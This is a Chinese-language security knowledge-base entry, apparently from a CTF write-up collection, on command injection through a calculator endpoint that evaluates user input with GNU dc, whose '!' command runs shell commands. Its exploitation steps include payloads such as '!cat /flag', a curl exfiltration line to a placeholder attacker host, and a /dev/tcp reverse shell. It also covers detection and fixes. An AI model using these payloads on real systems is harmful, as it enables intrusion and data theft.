---
id: web-generic-command-injection-dc-calculator-bang-shell-escape
title: 计算器服务把输入传给 GNU dc -e：dc 的 ! 命令直接执行 shell，算术接口变命令执行
type: scenario
domain: web
path: web/generic
technique: dc-calculator-bang-command-shell-escape
tags:
- web
- command-injection
- dc
- calculator
- subprocess
- rce
- gtfobins
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1129
  verified_at: '2026-12-13T07:26:28+08:00'
  notes: 已通读原文并逐张核对22图；图01 expression=!env回显flag证实dc的感叹号命令执行，源码subprocess.run dc -e与卡一致
url: /docs/web/generic/web-generic-command-injection-dc-calculator-bang-shell-escape/
draft: false
kb_aliases:
- dc -e 命令注入
- dc 计算器 RCE
- dc ! 执行命令
- GNU dc jail
- 计算器后门 !env
---

## 一句话结论

当“计算器”接口把用户输入原样传给 GNU `dc`（如 `subprocess.run(["dc","-e",expression])`）并回显 stdout 时，这个看似只做算术的接口可以被 dc 自身的 `!` 命令变成命令执行：`!` 后面的文本会被 dc 交给 shell 执行，输出同样进入 stdout 回显；提交 `!env`/`!cat /flag` 即可直接读环境变量和文件。

## 原理

- `dc` 是栈式任意精度计算器，但它的命令集不止算术：`!` 命令用于“执行 shell 命令”（GNU dc 手册：`!` 后接命令，dc 调用 shell 执行；`!<`/`!>` 还能执行后读取输入/重定向）。因此把用户输入当 dc 程序求值，等价于把用户输入当 dc 脚本，而 dc 脚本语言内建了 shell 逃逸。
- 程序用 argv 方式调用 `["dc","-e",expression]` 时并没有经过 shell，常见地会让人误以为安全；但命令执行发生在 dc 进程内部，与 subprocess 是否 `shell=True` 无关。
- 题目还把 `capture_output=True, text=True` 的 stdout 直接返回给 HTTP 响应，所以 `!env` 之类的命令输出会原样回显；即使不回显，也可以借 dc 的 `!` 做盲执行或外带（如 `!curl attacker/?x=$(cat /flag)`）。
- 本质：把“受限领域语言”解释器的完整命令集暴露给用户；解释器提供的便利命令（shell 转义、读写文件）就是逃逸面。

## 触发条件

- 服务端把用户可控字符串作为 `dc` 的程序输入执行（`dc -e "$input"`、`echo "$input" | dc`、`dc <file>` 等）。
- 只做了“看起来像数学表达式”的弱校验或没有校验 `!`、`?`、`q` 等 dc 命令；未使用真正的数学解析库。
- 子进程输出会回显（或存在可观测的副作用/外带通道）。
- 进程对目标文件/环境变量有读权限。

## 利用步骤

1. 提交 `1 2 + p` 或 `3*3` 确认服务由 dc 求值（栈式语法/输出格式）。
2. 提交 `!id`、`!env` 观察命令输出是否回显。
3. 读取目标：`!cat /flag`、`!env`（flag 常在环境变量）；需要外带时 `!curl http://attacker/?x=$(cat /flag | base64 -w0)`。
4. 需要交互 shell 时提交 `!sh` 或 `!bash -i >& /dev/tcp/attacker/port 0>&1`。

## PoC

```python
# 服务端伪代码
expression = request.form.get('expression')
result = subprocess.run(["dc", "-e", expression], capture_output=True, text=True)
return result.stdout
```

```text
# 请求
expression=!env
# 响应（节选）
HOSTNAME=...
flag=flag{...}
PWD=/app
```

```bash
# 本地等价验证
dc -e '!id'
# uid=0(root) gid=0(root) groups=0(root)
```

## 变体与关联

- 其它表面“只做计算”但内建逃逸的解释器：`awk`（`system()`/管道）、`bc`（部分实现/结合 `!`）、`sed` 的 `e` 命令、`vim` 的 `:!`、`git` 的 `-c core.pager` 等；选型取决于题目实际调用的二进制。
- dc 还支持 `?` 读取一行输入、`<`/`>` 等命令，可在 `!` 被单独过滤时配合使用；但过滤 `!` 之外还要考虑 `!<`/`!>` 形式。
- 关联：[[web-generic-perl-open-pipe-get-command-injection]]（领域语言内建管道执行）、[[web-generic-command-injection-longtask-name-blacklist-ifs-decimal-ip-wget-pipe]]（命令注入的过滤绕过思路）；本条是 dc 解释器专属的逃逸面。
- 边界：若服务用 Python `ast`/`sympy`/`bc` 等纯数学解析器且不启动 dc，则 `!` 不成立；若 dc 被替换为受限构建、或输入被严格正则限定为数字与运算符，也可阻断。

## 检测与防御

- 检测：审计所有 `subprocess`/`os.popen` 调用中把用户输入交给 `dc`、`awk`、`sed` 等“非 shell 解释器”的代码；对输入中出现 `!`、`?`、`|`、`<`、`>` 等 dc 控制字符告警；监控计算器接口的子进程输出中出现环境变量或文件内容。
- 修复：不要调用 dc 求值用户输入；用 Python `ast.literal_eval` + 白名单运算符实现四则运算，或使用 `safe_eval` 类库；若必须用 dc，先严格正则 `^[0-9+\-*/%^ p]+$` 校验并拒绝 `!` 等命令字符。
- 加固：计算进程以低权限用户、无敏感文件、无网络的沙箱运行；错误与输出不回显敏感内容。
